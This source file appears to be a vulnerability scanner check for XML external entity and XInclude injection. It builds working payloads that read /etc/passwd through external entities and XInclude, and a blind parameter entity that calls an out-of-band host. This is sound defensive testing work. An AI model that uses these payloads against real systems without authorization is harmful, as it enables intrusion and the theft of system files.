// XML external entities (CWE-611): the whole body replaced by a document reading a local
// file, an entity referenced from inside the recorded document (SOAP too), XInclude, a JSON
// endpoint that also parses XML, internal entity expansion (CWE-776) and a blind
// {{oast:xxe-oob}} parameter entity. One XXE/XInclude finding per exchange.

fn file_re() {
    "root:[^:\\n]*:0:0:"
}

fn remediation() {
    "Disable DTDs and external entity resolution (and XInclude) in the XML parser."
}

fn xinclude() {
    let root = "r" + kg_token();
    "<" + root + " xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include parse=\"text\" href=\"file:///etc/passwd\"/></" + root + ">"
}

// XML element text points of the body (no attributes, no nested values).
fn xml_text_points(ex, max) {
    let res = [];
    for p in kg_points(ex, max) {
        if p.kind == "xml" && !p.name.contains("/@") && !p.id.contains(">") {
            res.push(p);
        }
    }
    res
}

// `body` with `dtd` inserted after its XML declaration, else at the start.
fn with_dtd(body, dtd) {
    let lead = body;
    lead.trim();
    let decl_end = if lead.starts_with("<?xml") { body.index_of("?>") } else { -1 };
    if decl_end >= 0 {
        body.sub_string(0, decl_end + 2) + dtd + body.sub_string(decl_end + 2)
    } else {
        dtd + body
    }
}

// The blind parameter-entity document for root element `name`.
fn blind_doc(name) {
    let pe = "p" + kg_token();
    "<?xml version=\"1.0\"?><!DOCTYPE " + name + " [<!ENTITY % " + pe + " SYSTEM \"http://{{oast:xxe-oob}}/x\"> %" + pe + ";]><" + name + "/>"
}

// XInclude of /etc/passwd written into `points`; the first hit as an issue list.
fn try_xinclude(ex, points, raw) {
    for p in points {
        let r = scan.probe(ex.id, p.id, xinclude(), #{raw: raw});
        let m = regex_find(file_re(), r.body);
        if m != () {
            return [kg_issue("xinclude", "XInclude injection", "high", "certain", p, r,
                kg_around(r.body, m),
                "An XInclude element written into the value was processed and the included local file returned, so the value is parsed as XML on the server.",
                "611", remediation())];
        }
    }
    []
}

fn check(ex) {
    let req = history.request(ex.id);
    let ct = "";
    for h in req.headers {
        if h[0].to_lower() == "content-type" {
            ct = h[1].to_lower();
        }
    }
    let body = req.body;
    let trimmed = body;
    trimmed.trim();
    let en = "e" + kg_token();
    let ent = "<!ENTITY " + en + " SYSTEM \"file:///etc/passwd\">";

    // A JSON endpoint that also accepts XML.
    if ct.contains("json") && trimmed.starts_with("{") {
        let d = #{};
        try {
            d = json_decode(body);
        } catch (e) {
            return [];
        }
        let inner = "";
        if type_of(d) == "map" {
            for k in d.keys() {
                if regex_is_match("^[A-Za-z_][A-Za-z0-9_.-]{0,40}$", k) {
                    inner += "<" + k + ">&" + en + ";</" + k + ">";
                }
            }
        }
        if inner == "" { inner = "&" + en + ";"; }
        let doc = "<?xml version=\"1.0\"?><!DOCTYPE root [" + ent + "]><root>" + inner + "</root>";
        let r = scan.probe(ex.id, "", "", #{body: doc, content_type: "application/xml"});
        let m = regex_find(file_re(), r.body);
        if m != () {
            return [kg_issue("xxe", "XML external entity injection (JSON endpoint parses XML)", "high", "certain", #{kind: "body", name: "json sent as xml"}, r,
                kg_around(r.body, m),
                "The JSON endpoint also parsed an XML body, resolved an external entity in it and returned the file's content.",
                "611", remediation())];
        }
        kg_blind(ex.id, "", "", #{body: blind_doc("root"), content_type: "application/xml"});
        return [];
    }

    // Not XML: values may still end up in a server-side XML document.
    if !(ct.contains("xml") || trimmed.starts_with("<")) {
        if kg_strength() == "low" {
            return [];
        }
        let plain = [];
        for p in kg_points(ex, 10) {
            if ["query", "form", "json", "multipart"].contains(p.kind) {
                plain.push(p);
            }
        }
        return try_xinclude(ex, plain, false);
    }

    // Keep the document's root element name.
    let doc = body;
    doc.replace("<?", "<!");
    let root = regex_find("<[A-Za-z_][A-Za-z0-9_.:-]*", doc);
    let name = if root == () { "r" } else { root.sub_string(1) };
    if name == "" { name = "r"; }
    let send_ct = if ct == "" { "application/xml" } else { ct };

    // The whole document replaced.
    let whole = "<?xml version=\"1.0\"?><!DOCTYPE " + name + " [" + ent + "]><" + name + ">&" + en + ";</" + name + ">";
    let r = scan.probe(ex.id, "", "", #{body: whole, content_type: send_ct});
    let m = regex_find(file_re(), r.body);
    if m != () {
        return [kg_issue("xxe", "XML external entity injection", "high", "certain", #{kind: "body", name: "xml"}, r,
            kg_around(r.body, m),
            "An external entity in the XML body was resolved and its content returned.",
            "611", remediation())];
    }

    // Inside the recorded document: a DOCTYPE added, the entity referenced from one element.
    let texts = xml_text_points(ex, 12);
    let has_dtd = body.contains("<!DOCTYPE");
    if !has_dtd {
        let doc = with_dtd(body, "<!DOCTYPE " + name + " [" + ent + "]>");
        for p in texts {
            let r = scan.probe(ex.id, p.id, "&" + en + ";", #{raw: true, body: doc});
            let m = regex_find(file_re(), r.body);
            if m != () {
                return [kg_issue("xxe", "XML external entity injection", "high", "certain", p, r,
                    kg_around(r.body, m),
                    "A DOCTYPE added to the recorded document declared an external entity, and referencing it from this element returned the file's content.",
                    "611", remediation())];
            }
        }
    }

    let xi = try_xinclude(ex, texts, true);
    if xi.len() > 0 {
        return xi;
    }

    let found = [];
    // Internal entities expanded: the DTD is processed (the first step of entity attacks).
    if !has_dtd && texts.len() > 0 {
        let t = kg_token();
        let p = texts[0];
        let doc = with_dtd(body, "<!DOCTYPE " + name + " [<!ENTITY kge \"" + t + "\">]>");
        let r = scan.probe(ex.id, p.id, "&kge;&kge;", #{raw: true, body: doc});
        if r.body.contains(t + t) {
            found.push(kg_issue("xml-entity-expansion", "XML internal entities expanded (DTD processing enabled)", "low", "firm", p, r,
                kg_around(r.body, t + t),
                "An entity declared in a DOCTYPE added to the document was expanded in the response, so the parser processes DTDs; entity expansion attacks (billion laughs) and external entities may follow.",
                "776", "Disable DTD processing in the XML parser, or at least cap entity expansion."));
        }
    }

    kg_blind(ex.id, "", "", #{body: blind_doc(name), content_type: send_ct});
    found
}
